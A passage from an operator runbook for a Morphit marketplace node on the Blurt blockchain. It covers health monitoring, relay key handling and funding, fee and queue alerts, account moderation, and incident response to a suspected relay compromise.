> (Sally-operator finding So-3).
>
> **Exception — per-source price-feed status is automatic.**
> `morphit-ops health` shows each price provider, whether
> it answered this cycle, and the price it reported, with
> no env opt-in.  It travels in a top-level `price_feeds`
> block the indexer returns only when the request carries
> `X-Morphit-Local-Health: 1` — which the local ops-cli
> sends over the bridge and the public edge strips
> (`proxy_set_header X-Morphit-Local-Health "";`), so it's
> operator-only without exposing which of your feeds are
> down to a public caller.  `MORPHIT_INDEXER_VERBOSE_HEALTH`
> still gates the fuller diagnostics (operator balances,
> explorer pools, drift/disagreement) — the parts NEW-9-8
> protects.

### Monitoring the price-manipulation defenses (drift / disagreement / peer)

The `morphit_native` pricing stack ships three independent
price-manipulation defenses (ADR-0039 defenses B, C, F; ADR-0041).
As of all three surface in the verbose price block of
`/v1/health`, and each also log-alerts on a sustained breach, so you
can wire them into monitoring:

```
curl -s "http://127.0.0.1:8081/v1/health?verbose=1" \
  | jq '.diagnostics.price'
```

> **If your indexer does not bind loopback:** `morphit-ops health`
> tries `127.0.0.1:8081` first and then auto-probes your host's own
> bridge-gateway addresses (docker0 / br-*), so a container deployment
> that binds the bridge gateway (e.g. `172.20.0.1`, the shipped compose's) so its frontend
> container can reach it is found automatically — no flag needed. If
> it still can't reach it (an unusual bind address), pass
> `--url http://<host>:8081/v1/health` or set `MORPHIT_OPS_HEALTH_URL`.
> This read-only view never needs sudo.

When the optional price feed is enabled, `diagnostics.price` carries
`enabled`, `blurt_usd`, `source`, `updated_at`, `stale`, plus three
defense blocks (each `null` until it has data):

- **`drift` — Defense B (slow-drift).** `baseline` is the time-decayed
  moving baseline; `deviation` is the signed fraction the current
  price sits from it; `above_threshold` / `sustained_hours` / `alert`
  track a sustained divergence.  `alert: true` means the published
  price has been walking away from its own baseline for longer than
  the sustained window — the "frog in boiling water" attack the
  per-cycle smoothing cap can't see.  Peer-independent (works on a
  lone instance).
- **`disagreement` — Defense C (native vs external).** Compares the
  published external market price against the self-sovereign
  `morphit_native` price.  `active` / `deviation` / `sustained_hours`
  / `alert` track a sustained divergence between the two.  A `null`
  `external_price` means there was no external market price to compare
  this cycle (e.g. external sources briefly unreachable) — by design C
  stays quiet rather than comparing against the static floor (which
  would false-alarm).  Also peer-independent.
- **`peer` — Defense F (cross-instance).** Only meaningful once your
  instance is federated with ≥3 reachable peers. Every node samples (v1.21.15);
  `alert` can fire only where alerts are on —
  `MORPHIT_INDEXER_PEER_PRICE_MONITOR_ENABLED=true`, or a hidden-only node
  (empty `MORPHIT_INDEXER_RPC_ENDPOINTS`), whose samples ARE its primary price.
  `peers_queried` / `peer_median` / `my_price` / `deviation` /
  `above_threshold` / `alert` compare your derived price against the
  federation median.

**What to do on an alert.** None of these auto-correct the price (that
would be its own attack vector) — they make manipulation loud.  On a
sustained `alert: true`, treat the listing-fee USD echo as suspect
until you've investigated: check whether an external source is feeding
a bad number (`price.source`, `price.stale`), whether your on-chain
trade data looks manipulated (the
`/v1/price/morphit-native/receipt` endpoint shows the full
derivation), and — for `peer` — whether your instance is the outlier
or the federation is.  The same alerts appear in the indexer logs
(`price_drift_alert`, `price_source_disagreement`, and the peer
sample-cycle warnings).

### Monitoring RPC endpoint health

Both the indexer and the relay depend on a pool of public
Blurt RPC endpoints.  When **all** of them stop responding
(a DNS change, an upstream outage, a rate-limit wall), the
indexer stops advancing and the relay can't broadcast — but
the process keeps running, so the failure is easy to
misread.  `/v1/health` makes this visible without verbose
mode:

```
curl -s http://127.0.0.1:8081/v1/health \
  | jq '{rpc_endpoints_healthy, rpc_endpoints_total, lag_blocks}'
```

`rpc_endpoints_healthy` is how many endpoints are currently
reachable (out of cooldown), out of `rpc_endpoints_total`.
**If this reads `0` while the node is behind, RPC — not the
indexer — is the problem;** check your
`MORPHIT_INDEXER_RPC_ENDPOINTS` (indexer) /
`MORPHIT_RELAY_BLURT_RPC` (relay) list.  A non-zero count
with growing `lag_blocks` is normal during the initial
back-fill.

> **Friendlier: `morphit-ops health`.** Rather than curling and
> reading JSON, `morphit-ops health` (menu: "Check & operate" →
> "Node health — indexer, relay, system, services, canary") gives one
> consolidated view of the whole node:
> - **Indexer** — asks the indexer's own `/v1/health` and prints
>   synced/behind (with the lag in blocks) or unreachable, plus
>   version, uptime, and the healthy/total RPC count.
> - **Relay** — asks the relay's own `/v1/health` and gives the relay
>   its own verdict, because every signup and payment goes through it:
>   up; or up, but with no Blurt RPC node reachable, a balance it could
>   not read lately, a balance running low or below one signup's fee,
>   or a key that is not on its account's active authority
>   (`active_key` mismatch: it signs nothing until
>   `sudo morphit-ops edit-active-key` fixes it); or not answering
>   (with whether its service is stopped, failed or starting, and the
>   command to look or start it), an HTTP error, or something else
>   answering on its port. Then its version, uptime, Web Push state and
>   BLURT balance. Both checks also try the Docker bridge gateway when
>   loopback doesn't answer (see the note above).
> - **System** — CPU, memory, and root-disk usage of the box itself,
>   read locally (unprivileged: `os` counters, `/proc/meminfo`, and a
>   `statfs` on `/` — no config or DB access, so it works regardless of
>   file permissions, same as the rest of this view). Memory and disk
>   show used/total in GB with a percentage (disk uses the `df`-style
>   used-of-usable figure so it matches `df -h /`); a line reads
>   `unavailable` rather than failing if a metric can't be read. Useful
>   for spotting a saturated CPU or a filling disk — often the real
>   reason an indexer starts lagging.
> - **Services** — the read-only `systemctl` active-state of
>   `morphit-matrix-bot` and `morphit-mcp`. (The MCP runs the hardened
>   Streamable-HTTP transport on port 8124. The program's own default
>   address is `127.0.0.1`; the guided install sets `0.0.0.0` in
>   `/etc/morphit/mcp.env`, so the site's web server in Docker can
>   reach it, and the firewall keeps the public out. Either way,
>   besides the systemd service state you can check its liveness
>   directly, on your server:
>   `curl http://127.0.0.1:8124/health` → `{"status":"ok","transport":"http"}`
>   (if `MORPHIT_MCP_HTTP_HOST` in `mcp.env` names one address, such as
>   the Docker bridge gateway, use that address instead).)
> - **Canary** — whether `apps/web/build/canary.txt` is current
>   (parsed from its `Valid through:` line) or overdue for its weekly
>   regeneration. Since v1.3.5 the generator writes the sitewide human
>   format — `22 July, 2026 @ 23:45:18 UTC` — and health reads BOTH that
>   and the older Zulu ISO form (`2026-07-22T23:45:18Z`), so a canary you
>   signed before upgrading keeps verifying. Both are parsed strictly: a
>   misspelled month or a timestamp with no timezone reports `unparsable`
>   rather than being guessed at, because a canary's freshness is the
>   whole security signal and a silently-skewed one is worse than an
>   obviously broken one.
>
> It resolves the indexer URL from `--url`, then `MORPHIT_OPS_HEALTH_URL`,
> then `--host`/`--port` (or the indexer's own
> `MORPHIT_INDEXER_LISTEN_HOST`/`_PORT`), defaulting to
> `http://127.0.0.1:8081/v1/health`. It needs no config or DB, so it
> works as the unprivileged `morphit` user even when the `status`
> dashboard would EACCES. Exit code is `0` synced / `1`
> reachable-but-behind / `2` indexer-unreachable, so it drops into a
> cron health-check.
>
> The service and canary checks by hand (also read-only, no sudo):
>
> ```
> systemctl is-active morphit-matrix-bot      # or morphit-mcp, morphit-relay
> grep '^Valid through:' apps/web/build/canary.txt   # compare to today's date
> ```

For deep triage, verbose mode adds per-endpoint detail:

```
curl -s "http://127.0.0.1:8081/v1/health?verbose=1" \
  | jq '.diagnostics.rpc_endpoints'
# [{ url, state: open|half_open|closed, consecutive_failures,
#    cooldown_remaining_ms, ewma_latency_ms, last_success_age_s }]
```

### Catch-up fetches blocks in batches (v1.7.5)

The poller does **not** spend one HTTP request per block while
catching up.  It prefetches a 20-block window with a single
JSON-RPC 2.0 batch, then still applies those blocks one-per-
database-transaction.  A 5,000-block backlog is therefore 250
requests at the RPC node, not 5,000.

This matters because catch-up — not steady-state — is what gets
an instance rate-limited.  At the chain head an indexer asks for
about one block every 3 s and no node notices.  After downtime it
asks for thousands as fast as the pacer allows, and Morphit is
federated, so the nodes see that burst from every instance at
once.  Batching is the second of the four things the
`rpc.blurt.blog` operator asked us for (lower RPS, **batch**,
exponential backoff, jitter); the other three landed in v1.7.0.

Batch support is **discovered, not assumed**.  A node that
answers a batch with a single object rather than an array — or
one whose edge firewall rejects the batch array outright with a
4xx (many public Blurt nodes return HTTP 406 or 403 to a JSON-RPC
`[...]` POST while happily serving single calls; handled since
v1.8.1) — is recorded for the lifetime of the process and quietly
served by the old one-block-at-a-time path from then on.  Nothing
to configure, and nothing breaks on a node that can't (or won't)
batch: a single strict node can no longer stall the poller, so the
default six-node set works as-is with no manual endpoint-picking.
(Before v1.8.1 a batch 4xx was a fatal, non-rotatable error, so one
firewalled node leading the pool could freeze catch-up entirely —
`lag_blocks` climbing with a repeating `HTTP 406 (batch get_block)`
in the log.  If you see that on an older build, pinning
`MORPHIT_INDEXER_RPC_ENDPOINTS` to a node that serves batches is the
interim workaround; upgrading is the fix.)  If you want to confirm
your node is getting the benefit, watch the request rate against a
node during a catch-up: batching is working if it is roughly a
twentieth of the block rate.

`state` is `open` while an endpoint is in cooldown after
transport failures, `half_open` just after cooldown expires
(eligible to retry, not yet proven), `closed` when healthy.
A rate-limited (`HTTP 429`) or overloaded (`HTTP 502/503/504`)
response counts as a transport failure too, so a throttled
endpoint shows `open`, the node rotates away from it, and the
cooldown ladder backs off automatically instead of hammering
it — which is what the relay needed during the firefight.
A single dead endpoint is harmless — the pool rotates to a
healthy one within the same call; the count and the `state`
fields exist so you can spot a *degrading* endpoint before
it takes the whole list down.  (Endpoint URLs appear only in
the verbose block, which is env-opt-in per the note above.)

> dblurt's own internal "Didn't failover for error code:
> [...]" console line is **suppressed** — that pool does the
> real failover for us, and this `/v1/health` view is the
> authoritative signal.  If you still see that line, you're
> on a pre-beta5 build.

**Catch dead endpoints before they bite.**  You don't have
to wait for a stalled sync to discover an endpoint is gone:

- `morphit-ops doctor` probes every configured endpoint
  (`MORPHIT_INDEXER_RPC_ENDPOINTS` + `MORPHIT_RELAY_BLURT_RPC`)
  with a real `get_dynamic_global_properties` call and reports
  which are reachable, as part of its normal run.  Pass
  `--no-rpc` for a purely-local check (no network).  The RPC
  result is advisory — it does not change doctor's
  boot-readiness exit code (a node still *starts* with dead
  endpoints; it just can't sync), but an `All N endpoints
  unreachable` line is your cue to fix the list.
- `morphit-ops init` probes the list you enter during setup
  and warns (offering to edit) if any endpoint doesn't
  respond — so a typo or a decommissioned node is caught at
  config time, not at 3 a.m.

**Sensible defaults, shared by both services.**  If you leave
`MORPHIT_INDEXER_RPC_ENDPOINTS` and `MORPHIT_RELAY_BLURT_RPC`
unset, the indexer and relay both fall back to the *same*
vetted set of independent public nodes — so a fresh node can
never end up with one service pointed at working endpoints
and the other pointed at nothing (an asymmetry that bit a
real operator).  The wizard also writes that same set to both
explicitly.  The list is defined in one place
(`@morphit/operator-config`); to change it project-wide, edit
that constant — adding more nodes increases your
resilience against the simultaneous rate-limiting that public
RPC nodes occasionally hit under load.

When the relay runs out of BLURT, signups silently
start failing: the relay refuses them with
`503 relay_out_of_funds` ("temporarily unable to fund new
accounts") and logs `relay_low_balance_for_signups`.  This is recoverable
— top up the account and signups resume — but
visible to users in the interim.

### Public network-stats endpoint (`/v1/stats`)

Every node automatically serves a small, **aggregate-only** JSON summary at
`https://<your-instance>/v1/stats` — active/total orders, completed-trade
counts (lifetime + last 30 days), the tradable assets you support, and how
many assets/fiat currencies currently have live orders. It is **public, needs
no configuration**, and is rate-limited like the other read endpoints. It is
also linked from the site footer ("Stats").

The endpoint is intended for third-party P2P aggregators (RoboSats, Bisq,
Hodl Hodl, AgoraDesk peers, …) evaluating your instance for a marketplace
listing — point them there. By design it exposes **nothing per-account**: only
coarse counts and static config, so it can't be used to profile or correlate
individual traders. (Instance *configuration* — disabled assets/payment
methods, treasury addresses, fees — lives on `/v1/instance`.) There is
deliberately no trade-*volume* figure yet: order amounts span many fiat
currencies and aren't meaningfully summable without USD normalization, so the
endpoint reports counts rather than a misleading notional total.

---

## 1. Recurrent BLURT top-up setup (one-time)

Per ADR-0010 §4, `@morphit-relay` is refilled on a weekly cadence
from a funding account via Blurt's native `recurrent_transfer`
operation. Set this up once. It runs autonomously until the
configured duration expires.

### Prerequisites

- A funding account on Blurt that is NOT `@morphit-relay` and
  NOT `@morphit-fees`. This account holds the weekly disbursement
  pool and its active key lives on paper, not on any server.
- An accurate estimate of your weekly signup rate. Start
  conservative — 20 signups/week × (100 BLURT fee + 20 BLURT
  welcome + overhead) ≈ 2,500 BLURT/week.
- A period during which you plan to run Morphit. The
  `recurrent_transfer` op takes a `recurrence` in hours and an
  `executions` count. Reasonable defaults: `recurrence=168`
  (weekly), `executions=52` (one year).

### Procedure

1. On an air-gapped machine, load the funding account's active
   key. Use `dblurt` or any Blurt-compatible signer.

2. Build and sign a `recurrent_transfer` op:
   ```json
   [
     "recurrent_transfer",
     {
       "from":       "<funding-account>",
       "to":         "morphit-relay",
       "amount":     "2500.000 BLURT",
       "memo":       "morphit:weekly-topup",
       "recurrence": 168,
       "executions": 52,
       "extensions": []
     }
   ]
   ```

3. Broadcast the signed tx from the air-gapped machine to a
   Blurt RPC node (transfer the raw hex over sneakernet or QR
   code; never plug the air-gapped machine into a network).

4. Immediately **power down the air-gapped machine** and lock
   the funding account's active-key paper back in the safe.

5. Note the transaction ID in your operator journal along with
   the amount and end date. Set a calendar reminder for 11 months
   ahead to renew.

### Verifying the transfer is live

On any Blurt RPC, call `condenser_api.find_recurrent_transfers`
with the funding account name. You should see the new
recurrent_transfer with `remaining_executions` counting down
weekly.

### Stopping the recurrent transfer early

Broadcast another `recurrent_transfer` op with the same `from`
and `to` and `amount = "0.000 BLURT"`. Blurt interprets a zero
recurrent_transfer as a cancellation.

---

## 2. Relay account funding — the weekly ACT minting ceremony is REMOVED

> **This ceremony no longer exists (beta.28).** Blurt disabled
> `claim_account` / `create_claimed_account` at hard fork 2, so there are
> no Account Creation Tokens to mint. The relay now creates each account
> with a direct `account_create` op, paying the ~100 BLURT
> `account_creation_fee` **inline** from its liquid BLURT (ADR-0010, as
> amended 2026-06). There is no `mint-acts.ts` script, no weekly timer,
> and no `MORPHIT_RELAY_AUTOMINT_*` config — if you are upgrading from an
> older deploy, remove the `morphit-relay-mint-acts.service`/`.timer`
> units and any `MORPHIT_RELAY_AUTOMINT_*` / `MORPHIT_RELAY_WEEKLY_ACT_COUNT`
> lines from `relay.env`.
>
> **What this means for you as an operator:** keep `@morphit-relay`
> funded with enough liquid BLURT to cover signups — roughly one week of
> (≈100 BLURT creation fee + 4 BLURT starter balance + the welcome bonus per
> completed-trade signup). See **§0a** for the funding math and **§16**
> for the low-balance Matrix alert (`relay_low_balance_for_signups`). The
> relay refuses signups (`relay_out_of_funds`) when its liquid balance
> can't cover the fee + a small margin, and recovers automatically the
> moment you top it up.

---

## 3. Relay reboot

The relay's active key is held in process memory only (ADR-0010
§4). The key file on disk is an encrypted envelope; its passphrase
is supplied at boot by a systemd **encrypted credential**, so after
a reboot (planned or unplanned) the relay unlocks the key and
restarts **unattended** — no operator needs to type anything. (See
the Prerequisites below for the one-time credential setup; the same
steps appear in RUN-A-MORPHIT-NODE.md "Set up systemd services" for
a fresh install.)

### In-memory key handling (2026-05-07 audit)

For operators reasoning about the threat model: when the relay
decrypts its active-key envelope at boot, the scrypt-derived KDF
key and the intermediate plaintext Buffer are **explicitly zeroed
in a `finally` block** after use (see
`apps/relay/src/crypto/keyEnvelope.ts:decryptEnvelope`). The
`key-envelope-smoke.ts` runner enforces this discipline against
regressions — both the encrypt and decrypt paths must contain
`finally { key.fill(0); ... }` or the smoke fails.

**Residual surface (honest disclosure):** the decrypted WIF is
returned as a JS string and then stored in the in-memory
`UnlockedConfig`. JS strings are immutable and cannot be zeroed;
they live until V8 garbage collection or process exit. This is
intentional for the relay's persistent-signer role — it needs to
sign account_create ops continuously. An attacker who achieves
process-memory read access on the relay host can extract the WIF;
this is the threat the file-system permissions (0640, root-owned, group `morphit-relay`)
+ §37 server hardening + the encrypted-credential key unlock are
designed to defend against. There is no JS-level mitigation for
the immutable-string residue beyond the existing host-level
defenses.

**No operator action required for this audit.** The hardening
fixes are entirely in-process; existing key files, envelopes, and
passphrases continue to work unchanged. The guarantees you had
before this audit are still in place; the audit added defensive
zeroing for previously-unzeroed intermediate key material in the
KDF derivation step.

### Prerequisites (one-time setup)

The key file must be an encrypted envelope produced by
`apps/relay/scripts/encrypt-active-key.ts`. If you're still running with
a plaintext WIF file (dev / legacy), migrate now:

```sh
cd /opt/morphit
sudo node_modules/.bin/tsx apps/relay/scripts/encrypt-active-key.ts \
  /etc/morphit/keys/relay-active.key \
  /etc/morphit/keys/relay-active.enc
```

You'll be prompted for the passphrase twice. Choose something
you'll remember — there is no reset. Store it in your password
manager.

Then update the relay's env to point at the new file:

```sh
# /etc/morphit/relay.env
MORPHIT_RELAY_ACTIVE_KEY_FILE=/etc/morphit/keys/relay-active.enc
```

Then create the systemd **encrypted credential** that unlocks the
envelope at boot — this is what the shipped `morphit-relay.service`
requires (it will not start without it):

```sh
echo -n 'your-passphrase' | sudo systemd-creds encrypt \
  --name=relay_passphrase --with-key=host - /etc/morphit/relay_passphrase.cred
sudo chmod 0600 /etc/morphit/relay_passphrase.cred
```

This is how the installer seals it too (`--with-key=host`): the
credential is sealed to this host's systemd credential key
(`/var/lib/systemd/credential.secret`), not to a TPM. It
auto-decrypts on every start, so the relay comes up unattended.
Copying the `.cred` file alone to another machine gets an
attacker nothing; a copy of the whole disk (or of that host key
together with the file) unseals it. Use full-disk encryption
(LUKS, §37.11) if a stolen disk image is in your threat model. The
relay unit's `LoadCredentialEncrypted=relay_passphrase:…` hands the
decrypted value to the process as a tmpfs file via
`MORPHIT_RELAY_ACTIVE_KEY_PASSPHRASE_FILE` — the passphrase never
touches persistent disk in cleartext and never appears in the
process environment.

Verify by restarting the relay (`sudo systemctl restart
morphit-relay`) and confirming it reaches `active (running)` and
serves `/v1/health` with no prompt. Once it unlocks successfully,
securely destroy any remaining plaintext key:

```sh
sudo shred -u /etc/morphit/keys/relay-active.key
```

### Planned reboot

1. Notify the operator-on-call channel before rebooting.
2. `sudo systemctl stop morphit-relay.service` — this pauses
   the queue drainer. In-flight welcome bonuses finish; the
   queue stays on disk.
3. Reboot.
4. The enabled `morphit-relay.service` starts **automatically**
   on boot: systemd decrypts the credential, the relay unlocks
   its key into memory, and normal operation resumes — nothing
   to type. (If you'd disabled the unit, start it manually with
   `sudo systemctl start morphit-relay.service`.)
5. Check `systemctl status morphit-relay.service` — should be
   `active (running)`.
6. Check `/v1/health` — should report `status: ok` within a
   minute.

### Unplanned reboot (systemd crash, kernel panic, VPS
migration)

Same as above but skip the pre-notification. The queue drainer
can be down for hours without user-visible impact: pending
bonuses land eventually, new signups route to the normal
signup endpoint which doesn't require the drainer.

### The relay checks its own key against the chain

At start, and again while it runs, the relay compares the public key of
the key it unlocked with the relay account's active keys on the chain (its
owner key is accepted too). It decides the key is wrong only when two Blurt
RPC operators agree, so one node cannot make it stop by naming other keys or
by saying the account does not exist. With only one RPC operator configured,
that one's answer can say the key is right, never that it is wrong. When the
key is not one of the account's active keys — a
posting key pasted at install, another account's key, a key changed on
the chain since — the relay **refuses to sign**: it keeps running, new
signups are refused ("signups unavailable") and queued payments wait
(none are lost; they go out once the key is right). It writes one log
line, `active_key_not_on_chain`, with what is wrong and the command that
fixes it, at every check while the problem lasts. The quickest look, on
your server, is the line **Relay key:** of

```sh
sudo morphit-ops status
```

and the relay's log lines of the last fifteen minutes, on your server:

```sh
sudo journalctl -u morphit-relay --since "-15min" --no-pager | grep active_key
```

`active_key_matches_chain` means the key is right. When the chain
cannot be asked (or the RPC nodes do not agree), the relay logs
`active_key_check_unanswered`, asks again within a minute, and keeps its
last answer: if the chain had already said the key is wrong, it still
signs nothing; otherwise it signs as normal. Only a new answer from the
chain (normally: the key is right) ends a refusal. The relay's `/v1/health`, asked from the server itself, carries the same result in
its `active_key` block (`state`: `ok`, `mismatch`, `unknown` or
`unchecked`). `sudo morphit-ops health` and `sudo morphit-ops status` show it
too: a mismatch as ✗ with the fix commands. The fix, on your server: `sudo morphit-ops edit-active-key`
(paste the relay account's ACTIVE private key), then
`sudo systemctl restart morphit-relay`. The whole procedure:
[RECOVERING-FROM-WRONG-RELAY-KEY.md](RECOVERING-FROM-WRONG-RELAY-KEY.md).

### Forgot the passphrase

See section 8 (owner-key rotation). You'll need to rotate the
active key from paper backup.

---

## 4. Responding to a witness fee change alert

The indexer emits a `[witness-fee] fee_changed` log record when
it observes a change in Blurt's `account_creation_fee`. The
listing fee formula (ADR-0011) auto-adjusts; the alert is
informational.

The relay is the one place a fee change is not informational: it pays
the live fee on every signup, and above **1.5×** your configured
`MORPHIT_INDEXER_ACCOUNT_CREATION_FEE_BLURT` it refuses to create
accounts (code `relay_fee_spike`, journal `relay_fee_spike_refused`)
until you set the new value in `/etc/morphit/relay.env` and restart it —
see §18, "Fee-spike refusal".

To grep for this specifically in journalctl:

```sh
sudo journalctl -u morphit-indexer.service | grep '\[witness-fee\] fee_changed'
```

When logs are in JSON mode (`MORPHIT_LOG_FORMAT=json`):

```sh
sudo journalctl -u morphit-indexer.service \
  | jq 'select(.module=="witness-fee" and .event=="fee_changed")'
```

### What to check

1. Look at the new fee vs. old. A change of ±5% is normal
   witness adjustment; ±50% is unusual and worth investigating.
2. Check witness-governance channels (Blurt Discord, forum) for
   discussion of the change.
3. Re-evaluate Morphit's listing fee.

   **Note (2026-05-09 docs-fidelity audit):** Earlier
   versions of this doc referenced
   `MORPHIT_INDEXER_LISTING_FEE_AMORTIZATION_FACTOR` and
   `MORPHIT_INDEXER_LISTING_FEE_OPERATIONAL_MARGIN_BLURT` as
   the formula coefficients to adjust.  Those env vars are
   **not in the current code** — they were part of the
   USD-anchored fee model superseded by ADR-0011's BLURT-
   native amendment.

   The BLURT listing-fee base is chain-pinned in the signed
   release (§40.3a): every federated indexer enforces the same
   floor, and `MORPHIT_INDEXER_FEE_BASE_BLURT` is only a fallback
   used before the pin is read. Raising it on your node does not
   change what users pay. For listings in blocks from 2026-11-01
   00:00 UTC it is not used at all: every indexer judges by the base
   pinned at the listing's block, or 125 when none is pinned (§40.7, "The same fee rules on every node").

   So the runbook step is now: review the chain's new
   account-creation fee and whether your relay's balance still
   covers signups at your current rate. Your relay's fee-spike
   guard (above) is the one setting you must update.

4. If the new fee makes Morphit unsustainable at your current
   signup rate, consider:
   - Suspending new signups via nginx while you negotiate with
     the community.
   - Posting a transparency update on the Morphit Blurt
     community.

### Don't do

- Don't panic-adjust the fee mid-hour. The indexer's hourly
  poll gives you time to think.
- Don't expect a local `MORPHIT_INDEXER_FEE_BASE_BLURT` change
  to move the fee: the base is chain-pinned (§40.3a).

---

## 5. Responding to a relay-queue-stuck alert

If you notice rows in `relay_pending_transfers` with
`error_count` near the `queueMaxRetries` ceiling (default 3),
something is stuck.

**What the `last_error` states mean (v1.20.0).** The drainer writes
`broadcast_attempt_at` as a committed claim *before* it signs, records the
transaction id *before* it sends, and signs each transfer once. Since v1.24.6
the claim also writes its own random `claim_token` and a 20-minute lease
(`claim_lease_until`): no other drainer takes the row while the lease runs,
and a relay crash leaves the row waiting until the lease ends. A head read
that takes longer than the lease sends nothing and counts as a failure,
with the reason in `last_error`.

| `last_error` | Meaning |
|---|---|
| `in_flight` | Claimed; nothing signed yet |
| `in_flight trx_id=<id> exp=<ms>` | Signed; the id was recorded before sending |
| `outcome_unknown trx_id=<id> exp=<ms> checks=<n>` | Sent, but no node confirmed it; being settled from the relay account's history |
| `not_landed trx_id=<id> …` | At least two RPC operators (as the node list names them) agree it is absent after the signed expiration — only then is it re-sent |
| `escalated: …` | Could not be settled after `queueMaxSettleChecks` (default 30) checks |

An unknown outcome does NOT count toward `error_count`, so do not "fix"
such a row by hand — it settles itself (found → marked broadcast). An
**escalated** row is taken OUT of the queue and never re-sent
automatically; it is logged at error level with its `trx_id`. Check the
recipient's history for that id on a block explorer and send by hand only
if it is really absent. The relay's verbose `/v1/health` carries
`transfer_queue: { unsettled, escalated }` — non-zero `escalated` means act.

### Inspect the queue

```sql
SELECT id, recipient, kind, amount_blurt, reason,
       error_count, last_error, last_error_at, created_at
  FROM relay_pending_transfers
 WHERE broadcast_at IS NULL AND error_count >= 3  -- a stuck row sits at exactly queueMaxRetries (default 3)
 ORDER BY error_count DESC, created_at ASC;
```

Common causes:

- **Recipient account doesn't exist on chain.** Usually means
  the account was created but then deleted/never funded, or
  a bad recipient landed in the queue from a handler bug.
  Action: manually null this row's `broadcast_at` to something
  non-NULL (e.g. `NOW()`) with `broadcast_trx_id='manual-skip'`
  — the drainer will leave it alone.

- **Relay has no BLURT to fund the transfer.** Check the
  relay's balance on `blocks.blurtwallet.com`. If it's under
  the week's expected disbursement (20 BLURT × pending rows),
  top up from the funding account's paper active key.

- **All RPC endpoints unreachable.** Rare. Check
  `/v1/health` on the relay; if it reports `stale=true`,
  investigate network/DNS to the Blurt RPCs.

### Don't do

- Don't re-queue a row by decrementing `error_count`. The row
  is stuck for a reason — fix the root cause first, then
  either zero `error_count` (the drainer will retry) or leave
  it and let the operator pick it up manually.

---

## 6. Responding to a signup velocity spike

Not yet implemented as an automated alert, but the mechanism
is documented in ADR-0010 §4. Watch relay logs for unusual
signup rates: legitimate growth is gradual; a 10× spike in an
hour is not.

### Check first

1. Is this actual growth? A Reddit/HN mention can legitimately
   cause a spike. Look at Morphit's Blurt community for signs
   of organic interest.
2. Is one source making many requests? Morphit keeps no log of
   visitor addresses, so look at behaviour instead: the
   rate-limit refusals (`429`) the relay returns, the
   `signup-ceiling` alert, and the names created on chain
   (step 3 below).

### If it's abuse

1. Temporarily tighten nginx's `limit_req` for
   `/v1/account/create` to 1/day per IP. Reload nginx.
2. Check `relay_pending_transfers` for signup-dust entries from
   suspicious-looking accounts. Investigate patterns (shared
   creator, sequential timestamps).
3. If damage has been done (e.g., N fake accounts burned through
   the relay's BLURT), don't panic — wait for the pattern to die
   down. The relay pauses signups cleanly when its balance can't
   cover the fee.

### If it's genuine growth

1. Top up the relay's liquid BLURT (§0a / §1).
2. Consider raising the `MORPHIT_RELAY_CREATE_RATE_PER_DAY`
   temporarily to avoid false positives on enthusiastic users
   who complete a form multiple times.

---

## 6a. Moderating accounts — reviewing flags and blocking

The indexer raises four account-level abuse signals as it follows
the chain. Each one can suppress a reputation:

- **suspicious_reciprocity** (Self-trade Signal B) — two accounts
  mutually exchanging high-star reviews with no other
  counterparties (a likely self-trade ring inflating reputation).
- **related_accounts** (Self-trade Signal A) — accounts created
  in close temporal proximity by the same creator.
- **one-way pile-on** (Signal C) — several new, narrowly active
  accounts posting low-star reviews of the same account within a
  short time (a likely coordinated attack on its reputation).
- **review concentration** (Signal D) — a reviewer who puts most of
  their reviews, all high-star, on one account.

A flag is a *signal, not a verdict.* Investigate before acting —
many legitimate users review each other or sign up together.

### Reviewing flags

On your server:

```bash
sudo morphit-ops moderation              # all four signals, all time
sudo morphit-ops moderation --since=30d  # only the last 30 days
sudo morphit-ops moderation --type=related
sudo morphit-ops moderation --json       # machine-readable, no prompt
```

`--type` takes `reciprocity`, `related`, `pile_on` or `concentration`.
With no `--since`, every flag is shown, however old: a suppression does
not run out with time.

Or run `sudo morphit-ops` on a terminal and pick **Moderation —
review flags & block accounts** from the menu. The menu shows a
`⚠ N to review` marker next to that item when there are flags (all
four signals, all time — the same count as the screen) with no block
applied to either named account.

The screen lists each flag annotated with the involved accounts'
current block status (`[BLOCKED]`). On an interactive terminal it
then offers **Block an account**, **Unblock an account**, **Clear a
flag (restore an account)**, **Undo a clearance** and **Done** —
also when there is no flag to show. Enter picks **Done**.

### Blocking an account (instance-local)

```bash
sudo morphit-ops block <account> "optional reason"
sudo morphit-ops unblock <account>
```

Blocking is **instance-local and reversible.** It is NOT a chain
ban and requires no posting key — nothing is broadcast. It records
a row in `operator_blocks` (origin `local`) that hides the
account's listings everywhere this instance serves them:

- the public orderbook (`/v1/orderbook`)
- the per-account view (`/v1/orders/:account`)
- featured slots, the RSS feeds, and the live SSE stream
- the instance's own derived `morphit_native` / depeg price feeds
  (a blocked seller's orders are dropped from the median, so they
  can't move the price your instance computes from its orderbook)

What blocking does **NOT** do:

- It does not touch the account's BLURT, BTC, XMR, or any funds.
- It does not affect the account on the Blurt chain.
- It does not follow the account to other Morphit instances — the
  whole point of federation is that another operator can serve a
  user you've blocked, and vice-versa. Your block applies to
  **your instance only.**

A blocked user who visits your instance sees a banner explaining
that their posts are blocked on *this* instance, that they remain
visible on every other Morphit instance, and a link to the Agorise
Matrix room to appeal. The optional reason you pass is shown to
them.

> **Fees:** a listing fee already paid (BLURT/BTC/XMR) is not
> refunded on block — the fee bought a listing that is now hidden
> here but still visible on other instances. Blocking is a curation
> choice, not a billing action.

The legacy `morphit-ops abuse` (broadcast failures + signals, 24h)
and `morphit-ops flags` (signals + evidence) subcommands remain
available from the CLI for scripting/JSON, but the menu now routes
moderation through the unified screen above.

---

## 7. Suspected relay compromise

If you have reason to believe the relay VM has been
compromised (unexpected outbound connections, unknown
processes, missing files, sudo audit weirdness):

### Stop the bleeding — in order

1. **Immediately**: `sudo systemctl stop morphit-relay.service`.
   This flushes the active key from memory. Any attacker who
   was reading memory just lost their prize.
2. **Within 5 minutes**: revoke the weekly `recurrent_transfer`
   from the funding account (section 1 "Stopping the recurrent
   transfer early"). The funding account's active key is on
   paper — you'll need to do this from an air-gapped machine
   or trusted workstation. Requires you to leave the relay
   host.
3. **Within 30 minutes**: check the `@morphit-relay` account
   on chain for unauthorized transfers. If anything moved to
   an unknown account, you were compromised.

### Key rotation — within 24h

See section 8. You must rotate `@morphit-relay`'s active key
(and consider owner key) from paper backup. The old key is
presumed exfiltrated.

### Don't do

- Don't delete logs. You want them for forensics.
- Don't restart the service with the old key. If a key is
  suspected compromised, rotate before returning to service.

---

## 8. Owner-key rotation ceremony

